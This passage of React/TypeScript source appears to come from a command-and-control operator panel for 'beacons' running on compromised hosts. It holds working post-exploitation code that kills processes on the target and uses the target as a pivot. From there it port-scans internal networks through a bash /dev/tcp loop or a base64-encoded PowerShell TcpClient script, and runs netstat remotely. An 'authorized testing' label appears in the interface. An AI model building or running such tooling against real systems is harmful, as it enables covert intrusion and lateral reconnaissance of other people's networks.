          Inline Kill sends {isWin ? "taskkill /F" : "kill -9"} to the target process
        </span>
      </div>
      <div className="min-h-0 flex-1 overflow-auto">
        <table className="w-full">
          <thead className="sticky top-0 bg-zinc-900 text-zinc-500">
            <tr className="text-left">
              <th className="w-16 px-2 py-1">PID</th>
              <th>Command</th>
              <th className="w-14" />
            </tr>
          </thead>
          <tbody>
            {rows.length === 0 && (
              <tr>
                <td colSpan={3} className="py-4 text-center text-zinc-500">
                  {busy ? "Loading…" : "(refresh to load)"}
                </td>
              </tr>
            )}
            {rows.map((p) => (
              <tr key={p.pid} className="border-b border-zinc-800/60 hover:bg-zinc-800/60">
                <td className="px-2 py-0.5 font-mono text-zinc-300">{p.pid}</td>
                <td className="truncate font-mono text-zinc-400" title={p.cmd}>
                  {p.cmd}
                </td>
                <td>
                  <button className="text-[10px] text-red-400 hover:underline" onClick={() => kill(p.pid)}>
                    Kill
                  </button>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
      {raw && (
        <div className="max-h-8 overflow-auto border-t border-zinc-800 px-2 py-0.5 font-mono text-[10px] text-zinc-500">
          {raw.split("\n")[0]}
        </div>
      )}
    </div>
  );
}

// ---------- Network (internal scan + netstat) ----------

function NetworkPanel({ beacon }: { beacon: BeaconRow }) {
  const [host, setHost] = React.useState("127.0.0.1");
  const [ports, setPorts] = React.useState("22,80,443,3306,5432,6379,8080,8443");
  const [out, setOut] = React.useState("");
  const { busy, exec, run } = useTask(beacon.id);
  const isWin = (beacon.osType || "").toLowerCase().includes("win");

  // Probe with the target as a pivot: Linux = concurrent bash /dev/tcp; Windows = PowerShell TcpClient
  const scan = async () => {
    const ps = ports
      .split(",")
      .map((x) => x.trim())
      .filter(Boolean);
    setOut("[*] Scanning…");
    let r: { output: string; error?: string };
    if (isWin) {
      // The PS script goes through -EncodedCommand (base64 UTF-16LE), because -Command "...$var..." run via
      // cmd /C has its $ variables expanded and eaten by the PS command-line layer
      const script = `foreach($p in @(${ps.join(",")})){ $c=New-Object Net.Sockets.TcpClient; $a=$c.BeginConnect('${host}',$p,$null,$null); if($a.AsyncWaitHandle.WaitOne(900) -and $c.Connected){ Write-Output ('OPEN ${host}:' + $p) }; $c.Close() }; Write-Output 'SCAN-DONE'`;
      let bin = "";
      for (let i = 0; i < script.length; i++) {
        const cc = script.charCodeAt(i);
        bin += String.fromCharCode(cc & 0xff) + String.fromCharCode(cc >> 8);
      }
      r = await run("exec", { cmd: `powershell -NoProfile -EncodedCommand ${btoa(bin)}` }, 30000 + ps.length * 1200);
    } else {
      const p = ps.join(" ");
      r = await exec(
        `bash -c 'for p in ${p}; do (echo >/dev/tcp/${host}/$p) 2>/dev/null && echo "OPEN ${host}:$p"; done; echo SCAN-DONE'`,
      );
    }
    setOut(r.output || "[!] " + (r.error || "No output"));
  };

  const netstat = async () => {
    setOut("[*] Loading…");
    const r = await exec(isWin ? "netstat -ano" : "netstat -antp 2>/dev/null | head -60 || netstat -an | head -60");
    setOut(r.output || "[!] " + (r.error || "No output"));
  };

  return (
    <div className="flex h-full flex-col text-[13px]">
      <div className="flex flex-wrap items-center gap-1 border-b border-zinc-800 px-2 py-1">
        <input
          className="w-32 rounded border border-zinc-700 bg-zinc-800 px-2 py-1 font-mono text-zinc-200 outline-none"
          value={host}
          onChange={(e) => setHost(e.target.value)}
          placeholder="host"
        />
        <input
          className="w-56 rounded border border-zinc-700 bg-zinc-800 px-2 py-1 font-mono text-zinc-200 outline-none"
          value={ports}
          onChange={(e) => setPorts(e.target.value)}
          placeholder="ports"
        />
        <button
          className="rounded border border-zinc-700 bg-zinc-800 px-2 py-1 hover:bg-zinc-700 disabled:opacity-40"
          onClick={scan}
          disabled={busy}
        >
          Portscan
        </button>
        <button
          className="rounded border border-zinc-700 bg-zinc-800 px-2 py-1 hover:bg-zinc-700 disabled:opacity-40"
          onClick={netstat}
          disabled={busy}
        >
          netstat
        </button>
        <span className="text-zinc-500">Probe the internal network through the target host (authorized testing)</span>
      </div>
      <pre className="min-h-0 flex-1 overflow-auto whitespace-pre-wrap px-2 py-1 font-mono text-zinc-300">
        {out || "(results)"}
      </pre>
    </div>
  );
}
